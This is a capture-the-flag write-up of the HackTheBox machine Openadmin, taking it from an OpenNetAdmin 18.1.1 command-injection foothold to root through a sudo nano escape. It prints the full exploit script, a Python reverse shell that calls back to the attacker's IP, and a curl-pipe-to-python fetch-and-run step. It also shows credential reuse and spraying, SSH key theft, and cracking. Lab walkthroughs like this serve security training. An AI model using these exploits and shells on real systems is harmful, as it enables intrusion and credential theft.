# <div align="center">[Openadmin - HackTheBox writeup](https://app.hackthebox.com/machines/Openadmin)</div>

<div align="center">I used an OpenNetAdmin 18.1.1 RCE for a foothold, pivoted through reused MySQL credentials to SSH as jimmy, read an SSH key from a local-only web app to land as joanna, and finished with a sudo nano GTFOBins break-out to root.</div>

<div align="center"> <img alt="Difficulty: Easy" src="https://img.shields.io/badge/Difficulty-Easy-brightgreen" /> <img alt="OS: Linux" src="https://img.shields.io/badge/OS-Linux-blue" /> </div>

<p align="center"><img src="images/01-banner.png" alt="Openadmin" width="300" /></p>

## Introduction

Openadmin is an easy Linux box built around an outdated **OpenNetAdmin** install. I got my initial shell through a public **OpenNetAdmin 18.1.1** command injection, then found plaintext database credentials in the app config that were reused for SSH. From there I abused a sloppy internal **PHP** app that leaked joanna's encrypted SSH key, cracked it with **John**, and escalated to root through a **sudo nano** entry listed on **GTFOBins**.

## Enumeration

I started with a full service scan.

```
nmap -sC -sV -oA nmap/openadmin 10.129.1.145
```

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   2048 4b:98:df:85:d1:7e:f0:3d:da:48:cd:bc:92:00:b7:54 (RSA)
|   256 dc:eb:3d:c9:44:d1:18:b1:22:b4:cf:de:bd:6c:7a:54 (ECDSA)
|_  256 dc:ad:ca:3c:11:31:5b:6f:e6:a4:89:34:7c:9b:e5:50 (ED25519)
80/tcp open  http    Apache httpd 2.4.29 ((Ubuntu))
|_http-title: Apache2 Ubuntu Default Page: It works
|_http-server-header: Apache/2.4.29 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

Only SSH and HTTP. Port 80 served the default Apache page, so I went digging for content with gobuster.

```
gobuster dir -u 10.129.1.145 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -o gobuster-root.out
```

```
/music                (Status: 301) [Size: 312] [--> http://10.129.1.145/music/]
/artwork              (Status: 301) [Size: 314] [--> http://10.129.1.145/artwork/]
/sierra               (Status: 301) [Size: 313] [--> http://10.129.1.145/sierra/]
/server-status        (Status: 403) [Size: 277]
```

Browsing those pages and reading their source, the interesting find was that `/music/` linked to a login that lived under `/ona/`.

```
http://10.129.1.145/ona/
```

That page is OpenNetAdmin, and it helpfully printed its own version: **18.1.1**.

## Foothold - OpenNetAdmin RCE

I checked searchsploit for anything matching that version.

```
searchsploit opennetadmin
```

```
OpenNetAdmin 13.03.01 - Remote Code Execution                   | php/webapps/26682.txt
OpenNetAdmin 18.1.1 - Command Injection Exploit (Metasploit)    | php/webapps/47772.rb
OpenNetAdmin 18.1.1 - Remote Code Execution                     | php/webapps/47691.sh
```

The `47691.sh` script is a plain bash RCE that fits version 18.1.1, so I grabbed it.

```
searchsploit -m php/webapps/47691.sh
mv 47691.sh exploit.sh
```

The script just loops, reads a command, and posts it inside an `xajax` request that injects into a `ping` tooltip, wrapping the output between BEGIN and END markers so it can be pulled back out.

```bash
#!/bin/bash
URL="${1}"
while true;do
 echo -n "$ "; read cmd
 curl --silent -d "xajax=window_submit&xajaxr=1574117726710&xajaxargs[]=tooltips&xajaxargs[]=ip%3D%3E;echo \"BEGIN\";${cmd};echo \"END\"&xajaxargs[]=ping" "${URL}" | sed -n -e '/BEGIN/,/END/ p' | tail -n +2 | head -n -1
done
```

I pointed it at the `/ona/` path on the target and confirmed code execution.

```
bash exploit.sh http://10.129.1.145/ona/
$ whoami
www-data
$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

## Upgrading to a proper shell

The exploit shell is awkward because every command is a fresh HTTP request with no real TTY. I wanted a normal reverse shell. Bash and netcat reverse shells did not come back, but a plain outbound `nc 10.10.14.120 9001` connected fine, so it was not the firewall blocking me, it was the payload.

I hosted a Python reverse shell on my box and had the target curl and pipe it.

```
nc -lvnp 9001
```

I served this file.

```python
import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.10.14.120",9001));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);
```

```
python3 -m http.server 80
```

Then from the OpenNetAdmin shell I pulled it down and piped it to python3.

```
curl 10.10.14.120/test.py | python3
```

```
connect to [10.10.14.120] from (UNKNOWN) [10.129.189.9] 39476
/bin/sh: 0: can't access tty; job control turned off
$ whoami
www-data
```

I stabilized the shell with a PTY.

```
python3 -c 'import pty;pty.spawn("/bin/bash")'
```

```
# Ctrl+Z to background
stty raw -echo;fg
export TERM=xterm
```

## Lateral movement - credential reuse to jimmy

www-data has the OpenNetAdmin files, so I looked at its config for database credentials. The useful one was the local database settings file.

```
cd /opt/ona/www/local/config
cat database_settings.inc.php
```

That gave me a MySQL user and password.

```
ona_sys
n1nj4W4rri0R!
```

I logged into MySQL with it and dug through the app database.

```
mysql -u ona_sys -p
```

```
show databases;
```

```
+--------------------+
| Database           |
+--------------------+
| information_schema |
| ona_default        |
+--------------------+
```

```
use ona_default;
select id, username, password from users;
```

```
+----+----------+----------------------------------+
| id | username | password                         |
+----+----------+----------------------------------+
|  1 | guest    | 098f6bcd4621d373cade4e832627b4f6 |
|  2 | admin    | 21232f297a57a5a743894a0e4a801fc3 |
+----+----------+----------------------------------+
```

Those two MD5 hashes crack trivially to `test` and `admin`, but neither mattered much. The password that stood out was `n1nj4W4rri0R!` itself, so I built a short user list from accounts with a login shell and tested the credentials over SSH.

```
cat /etc/passwd | grep bash | awk -F: '{print $1}'
```

```
# users.txt
root
jimmy
joanna
```

```
# passwords.txt
n1nj4W4rri0R!
test
admin
```

```
medusa -h 10.129.189.141 -U users.txt -P passwords.txt -M ssh
```

```
ACCOUNT FOUND: [ssh] Host: 10.129.189.141 User: jimmy Password: n1nj4W4rri0R! [SUCCESS]
```

The database password was reused for jimmy's SSH account.

```
ssh jimmy@10.129.189.141
```

## Lateral movement - jimmy to joanna

As jimmy I looked for anything owned by me outside my home directory.

```
find / -user jimmy -ls 2>/dev/null
```

```
286763      4 drwxrwx---   2 jimmy    internal     4096 Nov 23  2019 /var/www/internal
282830      4 -rwxrwxr-x   1 jimmy    internal      339 Nov 23  2019 /var/www/internal/main.php
2644        4 -rwxrwxr-x   1 jimmy    internal      185 Nov 23  2019 /var/www/internal/logout.php
1387        4 -rwxrwxr-x   1 jimmy    internal     3229 Nov 22  2019 /var/www/internal/index.php
```

There is an internal web app I can read. Checking listening sockets showed it was served on a high local-only port.

```
ss -lntp
```

```
LISTEN   0   128   127.0.0.1:52846   0.0.0.0:*
```

The key file was `main.php`.

```
cat /var/www/internal/main.php
```

```php
<?php session_start(); if (!isset ($_SESSION['username'])) { header("Location: /index.php"); };
# Open Admin Trusted
# OpenAdmin
$output = shell_exec('cat /home/joanna/.ssh/id_rsa');
echo "<pre>$output</pre>";
?>
<html>
<h3>Don't forget your "ninja" password</h3>
Click here to logout <a href="logout.php" tite = "Logout">Session
</html>
```

This is a classic PHP mistake. The code calls `header("Location: /index.php")` when you are not logged in, but it never calls `die` afterwards, so execution keeps going and `shell_exec` still runs and prints joanna's private key. I just requested the page locally and the key fell out.

```
curl 127.0.0.1:52846/main.php
```

```
-----BEGIN RSA PRIVATE KEY-----
Proc-Type: 4,ENCRYPTED
DEK-Info: AES-128-CBC,2AF25344B8391A25A9B318F3FD767D6D

kG0UYIcGyaxupjQqaS2e1HqbhwRLlNctW2HfJeaKUjWZH4usiD9AtTnIKVUOpZN8
ad/StMWJ+MkQ5MnAMJglQeUbRxcBP6++Hh251jMcg8ygYcx1UMD03ZjaRuwcf0YO
...
K1I1cqiDbVE/bmiERK+G4rqa0t7VQN6t2VWetWrGb+Ahw/iMKhpITWLWApA3k9EN
-----END RSA PRIVATE KEY-----
```

The key is encrypted, and the "ninja" password hint did not work as a passphrase, so I cracked it with John.

```
vi ssh.key
chmod 600 ssh.key
ssh2john ssh.key > openadmin.ssh
john --wordlist=/usr/share/wordlists/rockyou.txt openadmin.ssh
```

```
bloodninjas       (ssh.key)
```

With the passphrase I logged in as joanna and grabbed the user flag.

```
ssh -i ssh.key joanna@10.129.183.214
# passphrase: bloodninjas
cat user.txt
ef984c9aa2b7d7cd5d66e9be16a71edc
```

As a side note, the same internal app has a second weakness in `index.php`. It compares the submitted password hash with a stored SHA-512 using PHP's loose `==` operator, which treats strings like `0e123...` as a zero exponent. A magic-hash password that SHA-512s to a `0e`-prefixed value would authenticate as jimmy through the login form. Reading the key out of `main.php` was faster, but the type-juggling flaw is there too.

## Privilege escalation - sudo nano to root

The first thing I checked as joanna was her sudo rights.

```
sudo -l
```

```
User joanna may run the following commands on openadmin:
    (ALL) NOPASSWD: /bin/nano /opt/priv
```

joanna can run nano as root with no password. nano is on GTFOBins, so I used its restricted-shell break-out to spawn a root shell from inside the editor.

```
sudo /bin/nano /opt/priv
```

Inside nano:

```
^R^X
reset; sh 1>&0 2>&0
```

That dropped me to a root shell, and I read the root flag.

```
# id
uid=0(root) gid=0(root) groups=0(root)
# cat /root/root.txt
9e6497b41dc08c08118ac52c567648e3
```

Rooted.
